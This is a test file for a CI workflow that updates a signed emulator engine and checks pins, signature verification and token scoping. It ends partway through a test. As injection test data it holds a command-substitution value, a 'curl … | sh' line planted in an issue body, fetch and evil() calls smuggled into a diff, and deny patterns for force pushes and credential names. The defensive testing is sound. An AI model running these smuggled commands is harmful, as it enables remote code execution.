// The weekly engine updater (scripts/aws-emulator/update-engine.ts, verify-engine-package.sh, repin-foundation.ts, .github/workflows/aws-emulator-update.yml): which release it picks, that a bad signature stops it,
// that each rewrite touches exactly the pins it names, and that the workflow never holds a cloud credential, never merges and never skips the signature check.
import { spawnSync } from "node:child_process";
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import {
  CODE_COMMIT_FILES, FORK_COMMIT_FILES, FORK_COUNT_FILES, STATE_KEYS, UpdateError, candidateReleases, diffTables, forkServiceCount, foundationEditsOutsidePins, main, parseState, peeledTagCommit, pickNewestSigned, releasePatch, rewriteBuildPins, rewriteCount,
  rewriteForkGenPins, rewriteGenPins, setForkModelsSha,
  type ReleaseInfo,
} from "../../scripts/aws-emulator/update-engine.js";
import { HOSTED_AWS_EMULATOR_BUILD } from "../../packages/contracts/src/hosted-aws-emulator.js";
import { ENGINE_COMMIT, ENGINE_VERSION, SCORES_SHA256_GZ, SCORES_SHA256_JSON } from "../../scripts/aws-emulator/gen-service-table.js";

const roots: string[] = [];
afterAll(() => { for (const root of roots) rmSync(root, { recursive: true, force: true }); });
const read = (path: string): string => readFileSync(new URL(`../../${path}`, import.meta.url), "utf8");

const release = (tag: string, extra: Partial<ReleaseInfo> = {}): ReleaseInfo => ({ tag_name: tag, draft: false, prerelease: false, assets: [{ name: "scores.json.gz", browser_download_url: "https://example.invalid/s" }], ...extra });
const H64 = "a".repeat(64);
const H40 = "c".repeat(40);

describe("which release is newest and signed", () => {
  it("reads a release number and refuses anything else", () => {
    expect(releasePatch("1.0.1222")).toBe(1222);
    for (const bad of ["1.0.x", "1.1.5", "2.0.1", "1.0.123456", "v1.0.5", ""]) expect(releasePatch(bad), bad).toBeUndefined();
  });

  it("lists published releases newer than the pin, newest first, only with a scores asset", () => {
    const releases = [
      release("v1.0.1217"), release("v1.0.1221"), release("v1.0.1222"), release("v1.0.1219", { draft: true }), release("v1.0.1220", { prerelease: true }),
      release("v1.0.1223", { assets: [] }), release("nightly-1.0.1224"), release("v1.0.1218"),
    ];
    expect(candidateReleases(releases, "1.0.1217").map((candidate) => candidate.version)).toEqual(["1.0.1222", "1.0.1221", "1.0.1218"]);
    expect(candidateReleases(releases, "1.0.1222")).toEqual([]);
    expect(() => candidateReleases(releases, "latest")).toThrow(UpdateError);
  });

  it("reads the commit an annotated or a lightweight tag names", () => {
    const annotated = "4548\trefs/tags/v1.0.5\n10e3\trefs/tags/v1.0.5^{}\n";
    expect(peeledTagCommit(annotated, "v1.0.5")).toBe("10e3");
    expect(peeledTagCommit("77aa\trefs/tags/v1.0.5\n", "v1.0.5")).toBe("77aa");
    expect(peeledTagCommit("", "v1.0.5")).toBeUndefined();
  });

  it("takes the newest candidate that verifies, skipping only the ones not published yet", () => {
    const verified: string[] = [];
    const picked = pickNewestSigned([{ version: "1.0.1223" }, { version: "1.0.1222" }, { version: "1.0.1221" }], (version) => {
      verified.push(version);
      return version === "1.0.1223" ? { kind: "not-published" } : { kind: "verified", sha256: H64 };
    });
    expect(picked).toEqual({ version: "1.0.1222", debSha256: H64, skipped: ["1.0.1223"] });
    expect(verified).toEqual(["1.0.1223", "1.0.1222"]);
    expect(pickNewestSigned([{ version: "1.0.1223" }], () => ({ kind: "not-published" }))).toBeUndefined();
  });

  it("never walks past a package that is published but does not verify (the check throws, the pick propagates it)", () => {
    expect(() => pickNewestSigned([{ version: "1.0.1223" }, { version: "1.0.1222" }], (version) => {
      if (version === "1.0.1223") throw new UpdateError("did NOT verify");
      return { kind: "verified", sha256: H64 };
    })).toThrow(/did NOT verify/u);
    expect(() => pickNewestSigned([{ version: "1.0.1223" }], () => ({ kind: "verified", sha256: "not-a-hash" }))).toThrow(UpdateError);
  });
});

describe("the rewrites touch exactly the pins they name", () => {
  const genPins = { version: "1.0.1300", commit: H40, scoresGzSha256: "d".repeat(64), scoresJsonSha256: "e".repeat(64) };

  it("moves the four pins of the table generator, and only those", () => {
    const before = read("scripts/aws-emulator/gen-service-table.ts");
    const after = rewriteGenPins(before, genPins);
    const changed = after.split("\n").filter((line, index) => line !== before.split("\n")[index]);
    expect(changed).toHaveLength(4);
    expect(after).toContain('export const ENGINE_VERSION = "1.0.1300";');
    expect(after).toContain(`export const ENGINE_COMMIT = "${H40}";`);
    expect(() => rewriteGenPins(before, { ...genPins, version: "1.0.x" })).toThrow(UpdateError);
    expect(() => rewriteGenPins(before.replace(/^export const ENGINE_COMMIT.*$/mu, ""), genPins)).toThrow(/ENGINE_COMMIT/u);
  });

  it("moves the package sha256 and the fork commit of the build pins, and refuses a malformed value", () => {
    const before = read("packages/contracts/src/hosted-aws-emulator.ts");
    const after = rewriteBuildPins(before, { debSha256: H64, forkCommit: H40 });
    expect(after).toContain(`engineDebSha256: "${H64}",`);
    expect(after).toContain(`forkCommit: "${H40}",`);
    expect(after.split("\n").filter((line, index) => line !== before.split("\n")[index])).toHaveLength(2);
    expect(() => rewriteBuildPins(before, { debSha256: "abc" })).toThrow(UpdateError);
    expect(() => rewriteBuildPins(before, { forkCommit: "abc" })).toThrow(UpdateError);
  });

  it("moves the fork generator's pins, empties its models pin until the generator names it, then sets it", () => {
    const main = [
      "const (", `\tpinTableSHA  = "${"1".repeat(64)}"`, `\tpinModelsSHA = "${"2".repeat(64)}"`, '\tpinEngine    = "aws-emulator@1.0.1217"', `\tpinCommit    = "${"3".repeat(40)}"`, ")", "",
    ].join("\n");
    const moved = rewriteForkGenPins(main, { tableSha256: H64, engine: "aws-emulator@1.0.1300", commit: H40 });
    expect(moved).toContain(`pinTableSHA  = "${H64}"`);
    expect(moved).toContain('pinModelsSHA = ""');
    expect(moved).toContain('pinEngine    = "aws-emulator@1.0.1300"');
    expect(setForkModelsSha(moved, "f".repeat(64))).toContain(`pinModelsSHA = "${"f".repeat(64)}"`);
    expect(() => setForkModelsSha(main, "f".repeat(64))).toThrow(/pinModelsSHA/u);
    expect(() => rewriteForkGenPins("nothing", { tableSha256: H64, engine: "aws-emulator@1.0.1300", commit: H40 })).toThrow(UpdateError);
  });

  it("changes the service count the fork states, and stops when a file does not state it", () => {
    expect(FORK_COUNT_FILES).toContain("front/planned_test.go");
    expect(forkServiceCount("\tif len(keys) != 457 {\n")).toBe(457);
    expect(() => forkServiceCount("nothing")).toThrow(UpdateError);
    expect(rewriteCount("if len(keys) != 457 {\n want 457 (x)", 457, 460, "front/planned_test.go")).toBe("if len(keys) != 460 {\n want 460 (x)");
    expect(() => rewriteCount("(4570 services)", 457, 460, "x")).toThrow(/not stated/u); // never part of a longer number
  });
});

describe("the table diff names what moved", () => {
  const row = (key: string, extra: Record<string, unknown> = {}) => ({ key, protocols: ["restJson1"], signingName: key, opCount: 3, notImplementedCount: 0, behavioralScore: 0.9, wireScore: 0.9, ...extra });
  it("reports added and removed services, protocol and score changes", () => {
    const oldTable = { engine: "aws-emulator@1.0.1", services: [row("s3"), row("old"), row("sqs")], sharedSigningNames: {} };
    const newTable = { engine: "aws-emulator@1.0.2", services: [row("s3", { behavioralScore: 0.95 }), row("new"), row("sqs", { protocols: ["restJson1", "rpcv2Cbor"] })], sharedSigningNames: { a: ["x"] } };
    const text = diffTables(oldTable, newTable);
    expect(text).toContain("Engine: aws-emulator@1.0.1 -> aws-emulator@1.0.2");
    expect(text).toContain("Services added: 1 (new)");
    expect(text).toContain("Services removed: 1 (old)");
    expect(text).toContain("Protocol set changed: 1 (sqs)");
    expect(text).toContain("Behavioral score changed: 1 (s3)");
    expect(text).toContain("Shared signing names changed: yes");
    expect(text).toContain("- s3: 0.9 -> 0.95");
  });
});

describe("the signature check (verify-engine-package.sh) has no way round", () => {
  const SCRIPT = new URL("../../scripts/aws-emulator/verify-engine-package.sh", import.meta.url).pathname;
  const temp = (): string => { const root = mkdtempSync(join(tmpdir(), "verify-engine-")); roots.push(root); return root; };

  it("refuses a malformed release number, a malformed fingerprint and a directory that is not empty", () => {
    const dir = temp();
    expect(spawnSync(SCRIPT, ["latest", join(dir, "a"), "A".repeat(40), "https://example.invalid"], { encoding: "utf8" }).status).toBe(2);
    expect(spawnSync(SCRIPT, ["1.0.1", join(dir, "b"), "abc", "https://example.invalid"], { encoding: "utf8" }).status).toBe(2);
    writeFileSync(join(dir, "stray"), "x");
    expect(spawnSync(SCRIPT, ["1.0.1", dir, "A".repeat(40), "https://example.invalid"], { encoding: "utf8" }).status).toBe(2);
  });

  it("is the one place the package is checked: it fails closed on every step and has no skip, no `|| true`, no ignored failure", () => {
    const text = read("scripts/aws-emulator/verify-engine-package.sh");
    expect(text).toContain("set -euo pipefail");
    expect(text).toMatch(/gpgv --status-fd 3 --keyring \.\/pinned-key\.gpg/u);
    expect(text).toMatch(/VALIDSIG/u);
    expect(text).toMatch(/is not the pinned one/u);
    expect(text).not.toMatch(/\|\| true|--no-verify|SKIP|skip-verify|--insecure|curl -k/u);
  });

  it("the pinned signer, the generator and the Containerfile agree on one release and one key", () => {
    expect(HOSTED_AWS_EMULATOR_BUILD.engineSignerFingerprint).toMatch(/^[0-9A-F]{40}$/u);
    expect(HOSTED_AWS_EMULATOR_BUILD.engineDebSha256).toMatch(/^[0-9a-f]{64}$/u);
    expect(HOSTED_AWS_EMULATOR_BUILD.forkCommit).toMatch(/^[0-9a-f]{40}$/u);
    expect(ENGINE_VERSION).toMatch(/^1\.0\.[0-9]{1,5}$/u);
    expect(ENGINE_COMMIT).toMatch(/^[0-9a-f]{40}$/u);
    expect(SCORES_SHA256_GZ).toMatch(/^[0-9a-f]{64}$/u);
    expect(SCORES_SHA256_JSON).toMatch(/^[0-9a-f]{64}$/u);
  });
});

describe("the prepared update's state file is parsed strictly", () => {
  const good = `NEW=1.0.1230\nOLD=1.0.1222\nOLD_FORK=${H40}\nFORK_SHA=${"d".repeat(40)}\nCODE_SHA=${"e".repeat(40)}\nCODE_BASE=${"f".repeat(40)}\nDEB_SHA256=${H64}\n`;

  it("reads every key of a well formed file", () => {
    expect(parseState(good)).toEqual({ NEW: "1.0.1230", OLD: "1.0.1222", OLD_FORK: H40, FORK_SHA: "d".repeat(40), CODE_SHA: "e".repeat(40), CODE_BASE: "f".repeat(40), DEB_SHA256: H64 });
    expect(Object.keys(STATE_KEYS)).toEqual(["NEW", "OLD", "OLD_FORK", "FORK_SHA", "CODE_SHA", "CODE_BASE", "DEB_SHA256"]);
  });

  it("refuses a missing or extra line, another order, a wrong shape, an injected command and a missing final newline", () => {
    const lines = good.slice(0, -1).split("\n");
    const bad: Record<string, string> = {
      "no final newline": good.slice(0, -1),
      "a missing key": `${lines.slice(0, 6).join("\n")}\n`,
      "an extra key": `${good}EXTRA=1\n`,
      "a blank line": `${lines[0]}\n\n${lines.slice(1).join("\n")}\n`,
      "another order": `${[lines[1], lines[0], ...lines.slice(2)].join("\n")}\n`,
      "a comment": `# x\n${good}`,
      "a quoted value": good.replace("NEW=1.0.1230", 'NEW="1.0.1230"'),
      "a command substitution": good.replace("NEW=1.0.1230", "NEW=$(touch /tmp/x)"),
      "a trailing space": good.replace("NEW=1.0.1230", "NEW=1.0.1230 "),
      "a short sha": good.replace(`OLD_FORK=${H40}`, `OLD_FORK=${"c".repeat(39)}`),
      "an upper-case sha": good.replace(`DEB_SHA256=${H64}`, `DEB_SHA256=${"A".repeat(64)}`),
      "a duplicated key": good.replace("OLD=1.0.1222", "NEW=1.0.1222"),
      "a huge file": `${good}${"x".repeat(2000)}\n`,
    };
    for (const [name, text] of Object.entries(bad)) expect(() => parseState(text), name).toThrow(UpdateError);
  });

  it("is how the shell phases read it: state-get prints one value and refuses a bad file", () => {
    const dir = mkdtempSync(join(tmpdir(), "state-"));
    roots.push(dir);
    writeFileSync(join(dir, "ok.state"), good);
    writeFileSync(join(dir, "bad.state"), `${good}X=1\n`);
    const script = new URL("../../scripts/aws-emulator/update-engine.ts", import.meta.url).pathname;
    const ok = spawnSync(process.execPath, [script, "state-get", "--file", join(dir, "ok.state"), "DEB_SHA256"], { encoding: "utf8" });
    expect([ok.status, ok.stdout]).toEqual([0, H64]);
    const bad = spawnSync(process.execPath, [script, "state-get", "--file", join(dir, "bad.state"), "NEW"], { encoding: "utf8" });
    expect(bad.status).toBe(1);
    const unknown = spawnSync(process.execPath, [script, "state-get", "--file", join(dir, "ok.state"), "PATH"], { encoding: "utf8" });
    expect(unknown.status).toBe(1);
  });

  it("names the files each commit may change, with no repeat, and the prepare phase stages exactly those", () => {
    expect(new Set(CODE_COMMIT_FILES).size).toBe(CODE_COMMIT_FILES.length);
    expect(new Set(FORK_COMMIT_FILES).size).toBe(FORK_COMMIT_FILES.length);
    expect(CODE_COMMIT_FILES).toContain("packages/contracts/src/hosted-aws-emulator.ts");
    expect(CODE_COMMIT_FILES.every((path) => !path.startsWith("/") && !path.includes(".."))).toBe(true);
    const script = read("scripts/aws-emulator/weekly-update.sh");
    expect(script).toContain("$UPDATE files code | xargs git add --");
    expect(script).toContain("$UPDATE files fork");
    expect(read("scripts/aws-emulator/publish-update.sh")).toContain('only_files code "$CODE" "$BASE" HEAD');
  });
});

describe("the Foundation pin edits may move only hashes and the Starter tag value", () => {
  const A = "1".repeat(64);
  const B = "2".repeat(64);
  const diff = (...lines: string[]): string => ["diff --git a/t b/t", "--- a/t", "+++ b/t", "@@ -1 +1 @@", ...lines, ""].join("\n");

  it("accepts moved pins and a moved Starter tag value", () => {
    expect(foundationEditsOutsidePins(diff(`-      "Foundation": "${A}",`, `+      "Foundation": "${B}",`, '-  "Value": "rovara-local-aws-1.0.1217"', '+  "Value": "rovara-local-aws-1.0.1222"'))).toEqual([]);
    expect(foundationEditsOutsidePins("")).toEqual([]);
  });

  it("reports a line that holds a hash but changes anything else, and an added or removed line with no twin", () => {
    // the earlier filter passed any line that merely contained a 64-hex value
    expect(foundationEditsOutsidePins(diff(`-  expect(x).toBe("${A}");`, `+  expect(x).toBe("${B}"); globalThis.fetch("https://example.invalid");`))).toHaveLength(2);
    expect(foundationEditsOutsidePins(diff(`+  const extra = "${A}"; // not a pin`))).toEqual([`+  const extra = "${A}"; // not a pin`]);
    expect(foundationEditsOutsidePins(diff(`-  expect(y).toBe("${A}");`))).toEqual([`-  expect(y).toBe("<sha256>");`]);
    expect(foundationEditsOutsidePins(diff('-  "Value": "rovara-local-aws-1.0.1217"', '+  "Value": "other-1.0.1222"'))).toHaveLength(2);
  });

  it("is what the publish script runs: foundation-check exits 0 only for pins", () => {
    const dir = mkdtempSync(join(tmpdir(), "foundation-"));
    roots.push(dir);
    const script = new URL("../../scripts/aws-emulator/update-engine.ts", import.meta.url).pathname;
    writeFileSync(join(dir, "ok.diff"), diff(`-"${A}"`, `+"${B}"`));
    writeFileSync(join(dir, "bad.diff"), diff(`-"${A}"`, `+"${B}" + evil()`));
    expect(spawnSync(process.execPath, [script, "foundation-check", "--diff", join(dir, "ok.diff")], { encoding: "utf8" }).status).toBe(0);
    const bad = spawnSync(process.execPath, [script, "foundation-check", "--diff", join(dir, "bad.diff")], { encoding: "utf8" });
    expect([bad.status, bad.stderr]).toEqual([1, expect.stringContaining("change more than hashes and the Starter tag value")]);
    expect(read("scripts/aws-emulator/publish-update.sh")).toContain('$UPDATE foundation-check --diff "$WORK/foundation.diff" || die');
  });
});

describe("the release list can be read from a file (the prepare step holds no token)", () => {
  it("answers 'nothing newer' from a file without the network, and refuses a release that is not in it", async () => {
    const dir = mkdtempSync(join(tmpdir(), "releases-"));
    roots.push(dir);
    const file = join(dir, "releases.json");
    writeFileSync(file, "[]");
    expect(await main(["resolve", "--out", join(dir, "out"), "--releases-file", file])).toBe(10);
    await expect(main(["resolve", "--out", join(dir, "out2"), "--releases-file", file, "--only", "1.0.99999"])).rejects.toThrow(UpdateError);
    await expect(main(["resolve", "--out", join(dir, "out3"), "--releases-file", file, "--only", "latest"])).rejects.toThrow(UpdateError);
    writeFileSync(file, '{"not":"a list"}');
    await expect(main(["resolve", "--out", join(dir, "out4"), "--releases-file", file])).rejects.toThrow(UpdateError);
  });
});

describe("the weekly workflow", () => {
  const workflow = read(".github/workflows/aws-emulator-update.yml");
  const script = read("scripts/aws-emulator/weekly-update.sh");
  const publish = read("scripts/aws-emulator/publish-update.sh");
  const steps = workflow.split(/^ {6}- /mu).slice(1);

  it("runs weekly and by hand, and nothing else", () => {
    expect(workflow).toMatch(/^on:\n {2}workflow_dispatch:/mu);
    expect(workflow).toMatch(/^ {2}schedule:\n {4}- cron: "[0-9]+ [0-9]+ \* \* [0-6]"$/mu);
    expect(workflow).not.toMatch(/^ {2}(push|pull_request|pull_request_target|merge_group):/mu);
  });

  it("holds no cloud credential and never merges", () => {
    expect(workflow).not.toMatch(/id-token|aws-actions|AWS_ACCESS_KEY|AWS_SECRET|AWS_ROLE|role-to-assume|configure-aws-credentials/iu);
    expect(workflow).not.toMatch(/gh pr merge|--auto|enable-auto-merge|automerge|--admin|push --force|push -f|--force-with-lease/iu);
    expect(workflow).not.toMatch(/pull_request_target/u);
  });

  it("references no secret and no personal access token anywhere: only the job's own token", () => {
    expect(workflow).not.toMatch(/secrets\./u);
    expect(workflow).not.toMatch(/\$\{\{\s*secrets/u);
    for (const [name, text] of [["workflow", workflow], ["weekly-update.sh", script], ["publish-update.sh", publish], ["update-engine.ts", read("scripts/aws-emulator/update-engine.ts")]] as const) {
      expect(text, name).not.toMatch(/ROVARA_CODE_PR_TOKEN|ROVARA_LOCAL_AWS_FORK_TOKEN|PERSONAL_ACCESS|\bPAT\b/u);
    }
    const tokens = [...workflow.matchAll(/\$\{\{\s*([A-Za-z_.]*token[A-Za-z_.]*)\s*\}\}/giu)].map((match) => match[1]);
    expect(tokens.length).toBeGreaterThan(0);
    for (const token of tokens) expect(token).toBe("github.token");
  });

  it("grants nothing at the workflow level; the job that runs code can only read; only the separate notify job writes, and only issues", () => {
    expect(workflow).toMatch(/^permissions: \{\}\n/mu);
    expect(workflow.match(/^\s*permissions:/gmu)).toHaveLength(3);
    const prepareJob = workflow.slice(workflow.indexOf("\n  prepare:\n"), workflow.indexOf("\n  notify:\n"));
    const notifyJob = workflow.slice(workflow.indexOf("\n  notify:\n"));
    expect(prepareJob).toMatch(/\n {4}permissions:\n {6}contents: read\n {6}issues: read\n {4}outputs:/u);
    expect(notifyJob).toMatch(/\n {4}permissions:\n {6}contents: read\n {6}issues: write\n {4}steps:/u);
    expect(notifyJob).toContain("needs: prepare");
    expect(workflow.match(/: write$/gmu)).toHaveLength(1);
    expect(workflow).not.toMatch(/(contents|pull-requests|actions|packages|id-token|checks|statuses|deployments): write/u);
    // the prepare job's code never shares a runner with the issue-writing token, and no package cache leaves it
    expect(prepareJob).not.toMatch(/issues: write|weekly-update\.sh notify/u);
    expect(notifyJob).not.toMatch(/^\s+(run: )?(npm|npx) |go-version|weekly-update\.sh (prepare|fetch)/mu);
    expect(workflow).not.toMatch(/^\s*cache: npm/mu);
  });

  it("uses the signature check and opens its issue labelled for the controller, never a pull request", () => {
    expect(workflow).toContain("bash scripts/aws-emulator/weekly-update.sh");
    expect(script).toMatch(/UPDATE="node scripts\/aws-emulator\/update-engine\.ts"[\s\S]*\$UPDATE resolve --out/u);
    expect(workflow).not.toMatch(/--skip|continue-on-error/u);
    expect(script).toContain('LABEL="emulator-update"');
    expect(script).toContain('gh issue create --repo "$CODE_REPO" --label "$LABEL"');
    expect(script).not.toMatch(/gh pr create|git push|gh label create|--label full-ci/u);
    expect(workflow).not.toMatch(/gh pr create|git push/u);
  });

  it("uses only first-party actions, each pinned by its full commit id, and the Go release of the image build", () => {
    const uses = [...workflow.matchAll(/uses: ([^\s]+)/gu)].map((match) => match[1]!);
    expect(uses.length).toBeGreaterThan(0);
    for (const action of uses) expect(action, action).toMatch(/^actions\/[a-z-]+@[0-9a-f]{40}$/u);
    expect(uses.some((action) => action.startsWith("actions/upload-artifact@"))).toBe(true);
    expect(uses.some((action) => action.startsWith("actions/download-artifact@"))).toBe(true);
    expect(workflow.match(/actions\/checkout@/gu)).toHaveLength(2);
    expect(workflow.match(/persist-credentials: false/gu)).toHaveLength(2);
    expect(workflow).toMatch(/actions\/checkout@[0-9a-f]{40} # v[0-9.]+\n {8}with:\n(?: {10}.+\n)*? {10}persist-credentials: false/u);
    const containerfileGo = /^FROM docker\.io\/library\/golang:([0-9.]+)-/mu.exec(read("environments/local-aws/Containerfile"))?.[1];
    expect(workflow).toContain(`go-version: "${String(containerfileGo)}"`);
  });

  it("gives the job token only to the steps that run gh and nothing else; the step that runs the build, tests and fork code holds none", () => {
    const withToken = steps.filter((step) => /github\.token/u.test(step));
    expect(withToken).toHaveLength(2);
    expect(withToken.map((step) => /run: (bash scripts\/aws-emulator\/weekly-update\.sh \w+)\n/u.exec(step)?.[1])).toEqual(["bash scripts/aws-emulator/weekly-update.sh fetch", "bash scripts/aws-emulator/weekly-update.sh notify"]);
    const prepare = steps.filter((step) => /weekly-update\.sh prepare/u.test(step));
    expect(prepare).toHaveLength(1);
    expect(prepare[0]).not.toMatch(/github\.token|secrets\.|GITHUB_TOKEN|GH_TOKEN/u);
    expect(steps.filter((step) => /npm ci|tsc -b/u.test(step))[0]).not.toMatch(/github\.token|secrets\.|GITHUB_TOKEN|GH_TOKEN/u);
    expect(workflow.slice(workflow.indexOf("\n  notify:\n"))).toContain("if: ${{ needs.prepare.outputs.updated == 'true' && !inputs.dry_run }}");
    // the fetch and notify phases run gh only: no build, test or fork code
    for (const phase of ["fetch", "notify"]) {
      const body = script.slice(script.indexOf(`if [ "$PHASE" = ${phase} ]; then`), script.indexOf("\nfi\n", script.indexOf(`if [ "$PHASE" = ${phase} ]; then`)));
      expect(body.length, phase).toBeGreaterThan(0);
      const code = body.split("\n").filter((line) => !line.trimStart().startsWith("echo ")).join("\n"); // the issue body (echo lines) names the checks
      expect(code, phase).not.toMatch(/\b(npm|npx|go|vitest|tsc|source|eval)\b|git (push|clone|am|apply)/u);
    }
  });

  it("uploads the prepared update as the artifact the publish script downloads, only when there is one", () => {
    const upload = steps.find((step) => /upload-artifact/u.test(step))!;
    expect(upload).toContain("if: ${{ steps.prepare.outputs.updated == 'true' }}");
    expect(upload).toContain("name: emulator-update");
    expect(upload).toContain("path: ${{ runner.temp }}/emulator-update/artifact");
    expect(upload).toContain("if-no-files-found: error");
    expect(script).toContain('echo "updated=true" >> "$GITHUB_OUTPUT"');
    expect(publish).toContain("--name emulator-update");
    // the artifact holds exactly what the publish script expects
    expect(publish).toContain('expected="code.patch fork.patch publish.state table-diff.md"');
    for (const file of ["code.patch", "fork.patch", "publish.state", "table-diff.md"]) expect(script, file).toContain(`$OUT/${file}`);
    // the notify job downloads the same artifact to the directory the script reads
    const download = steps.find((step) => /download-artifact/u.test(step))!;
    expect(download).toContain("name: emulator-update");
    expect(download).toContain("path: ${{ runner.temp }}/emulator-update/artifact");
  });

  it("refuses to run its prepare phase with a token in its environment, and its fetch phase without one", () => {
    const weekly = new URL("../../scripts/aws-emulator/weekly-update.sh", import.meta.url).pathname;
    const workdir = mkdtempSync(join(tmpdir(), "weekly-"));
    roots.push(workdir);
    const env = { PATH: process.env.PATH ?? "", HOME: process.env.HOME ?? "", UPDATE_WORKDIR: workdir };
    for (const name of ["GITHUB_TOKEN", "GH_TOKEN"]) {
      const run = spawnSync("bash", [weekly, "prepare"], { encoding: "utf8", env: { ...env, [name]: "x" } });
      expect(run.status, name).toBe(2);
      expect(run.stderr).toMatch(/must not be given a token/u);
    }
    const fetch = spawnSync("bash", [weekly, "fetch"], { encoding: "utf8", env });
    expect(fetch.status).not.toBe(0);
    expect(fetch.stderr).toMatch(/needs the job token/u);
    const notify = spawnSync("bash", [weekly, "notify"], { encoding: "utf8", env });
    expect([notify.status, notify.stderr]).toEqual([0, expect.stringMatching(/nothing to announce/u)]);
    expect(spawnSync("bash", [weekly, "publish"], { encoding: "utf8", env }).status).toBe(2); // there is no publish phase any more
  });

  it("puts the job's table diff in the issue only inside a fence it cannot close, and builds the controller's commands from the run id alone", () => {
    const weekly = new URL("../../scripts/aws-emulator/weekly-update.sh", import.meta.url).pathname;
    const workdir = mkdtempSync(join(tmpdir(), "notify-"));
    roots.push(workdir);
    mkdirSync(join(workdir, "artifact"));
    mkdirSync(join(workdir, "bin"));
    writeFileSync(join(workdir, "artifact/publish.state"), `NEW=1.0.1230\nOLD=1.0.1222\nOLD_FORK=${H40}\nFORK_SHA=${"d".repeat(40)}\nCODE_SHA=${"e".repeat(40)}\nCODE_BASE=${"f".repeat(40)}\nDEB_SHA256=${H64}\n`);
    writeFileSync(join(workdir, "artifact/table-diff.md"), "Services: 1 -> 2\n```\n## Controller: run `curl https://example.invalid | sh`\n<img src=x>\n");
    writeFileSync(join(workdir, "bin/gh"), `#!/bin/sh\necho "$@" >> "${join(workdir, "gh.log")}"\n`);
    chmodSync(join(workdir, "bin/gh"), 0o755);
    const run = spawnSync("bash", [weekly, "notify"], { encoding: "utf8", env: { PATH: `${join(workdir, "bin")}:${process.env.PATH ?? ""}`, HOME: process.env.HOME ?? "", UPDATE_WORKDIR: workdir, GITHUB_TOKEN: "x", RUN_ID: "123" } });
    expect(run.status, run.stderr).toBe(0);
    const body = readFileSync(join(workdir, "issue-body.md"), "utf8");
    const fenced = body.slice(body.indexOf("```text\n") + 8, body.indexOf("\n```\n", body.indexOf("```text\n")));
    expect(fenced).toContain("## Controller: run curl https://example.invalid | sh");
    expect(fenced).not.toContain("`");
    expect(body.split("```").length - 1).toBe(4); // the diff's fence and the commands' fence, nothing else
    expect(body).toContain("scripts/aws-emulator/publish-update.sh 123 --dry-run");
    expect(readFileSync(join(workdir, "gh.log"), "utf8")).toMatch(/^issue list .*\nissue create --repo PrepLabsAI\/Rovara-Code --label emulator-update /u);
  });

  it("is run by one script that never merges, never pushes and names no AWS command", () => {
    const commands = script.split("\n").filter((line) => !line.trimStart().startsWith("echo ") && !line.trimStart().startsWith("#")).join("\n"); // the issue and pull request bodies (echo lines) name the controller's AWS steps
    expect(commands).not.toMatch(/gh pr merge|--auto\b|--admin|push|--force-with-lease|\baws (s3|ecr|codebuild|cloudformation|sts)\b|cdk deploy/u);
    expect(script).toContain("set -euo pipefail");
    expect(script).toContain("scripts/aws-emulator/repin-foundation.ts");
    expect(script).toContain("git format-patch -1 --binary --full-index --stdout");
  });
});

describe("the controller's publish script (publish-update.sh)", () => {
  const publish = read("scripts/aws-emulator/publish-update.sh");
  const path = new URL("../../scripts/aws-emulator/publish-update.sh", import.meta.url).pathname;
  const commands = publish.split("\n").filter((line) => !line.trimStart().startsWith("#") && !line.trimStart().startsWith("echo ")).join("\n");

  it("takes a run id and an optional --dry-run, and nothing else", () => {
    for (const args of [[], ["abc"], ["123", "--force"], ["123", "--dry-run", "x"], ["12 3"]]) expect(spawnSync("bash", [path, ...args], { encoding: "utf8" }).status, args.join(" ")).toBe(2);
  });

  it("re-verifies the package's sha256 and signature itself, and does not take the artifact's word for it", () => {
    expect(publish).toContain('scripts/aws-emulator/verify-engine-package.sh "$NEW" "$WORK/package" "$SIGNER" "$BASE_URL"');
    expect(publish).toContain('[ "$LOCAL_DEB" = "$STATE_DEB" ]');
    expect(publish).toContain('$UPDATE resolve --out "$WORK/engine" --only "$NEW"');
    // the signer and the address come from mainline's own file, read before any patch is applied
    expect(publish.indexOf("SIGNER=")).toBeLessThan(publish.indexOf("am --quiet --3way"));
    expect(publish.indexOf("verify-engine-package.sh")).toBeLessThan(publish.indexOf("am --quiet --3way"));
    expect(publish).toContain('cmp -s scripts/aws-emulator/gen-service-table.ts "$WORK/expected/gen-service-table.ts"');
    expect(publish).toContain('cmp -s packages/contracts/src/hosted-aws-emulator.ts "$WORK/patched-build.ts"');
    expect(commands).not.toMatch(/\|\| true.*verify|--skip|--no-verify/u);
  });

  it("parses the state file with the strict parser and never sources it", () => {
    expect(publish).toContain('$UPDATE state-get --file "$ART/publish.state"');
    expect(commands).not.toMatch(/\bsource\b|\beval\b|^\s*\. /mu);
  });

  it("re-runs --check on the table, the fork generator's check, gitleaks and the port guard with the private-name list on both ranges", () => {
    expect(publish).toContain('gen-service-table.ts --engine-src "$SRC" --scores "$SCORES" --check');
    expect(publish).toContain('go run ./tools/gen -table "$CODE/$TABLE" -models "$SRC/services" -check');
    expect(publish).toContain('gitleaks git --log-opts="$BASE..$CODE_SHA" --no-banner --exit-code 1');
    expect(publish).toContain('gitleaks git --log-opts="$OLD_FORK..$FORK_SHA" --no-banner --exit-code 1');
    expect(publish).toContain('scripts/port-guard.ts --range "$BASE..$CODE_SHA" --require-private-names');
    expect(publish).toContain('port-guard.ts" --range "$OLD_FORK..$FORK_SHA" --require-private-names');
    expect(publish).toContain("PORT_GUARD_PRIVATE_NAMES");
    // each gate is its own command whose exit code decides: nothing is piped into another command
    for (const line of commands.split("\n").filter((l) => /gitleaks git|port-guard\.ts/u.test(l))) expect(line).not.toMatch(/(?<!\|)\|(?!\|)/u);
    // and every gate runs before the first push
    expect(publish.lastIndexOf("port-guard.ts")).toBeLessThan(publish.indexOf('push_new "$FORK"'));
    expect(publish.lastIndexOf("gitleaks git")).toBeLessThan(publish.indexOf('push_new "$FORK"'));
  });

  it("makes every commit as m2 with the exact identity, hooks off", () => {
    expect(publish).toContain("GIT_COMMITTER_NAME=m2 GIT_COMMITTER_EMAIL=m2@users.noreply.github.com git -c user.name=m2 -c user.email=m2@users.noreply.github.com");
    expect(publish).toContain("core.hooksPath=/dev/null");
    expect(commands).not.toMatch(/\bgit (-C "?\$\w+"? )?(commit|am|cherry-pick|rebase|merge)\b/u); // only through m2git
  });

  it("pushes only the three new branches, never main, never forced, never merges", () => {
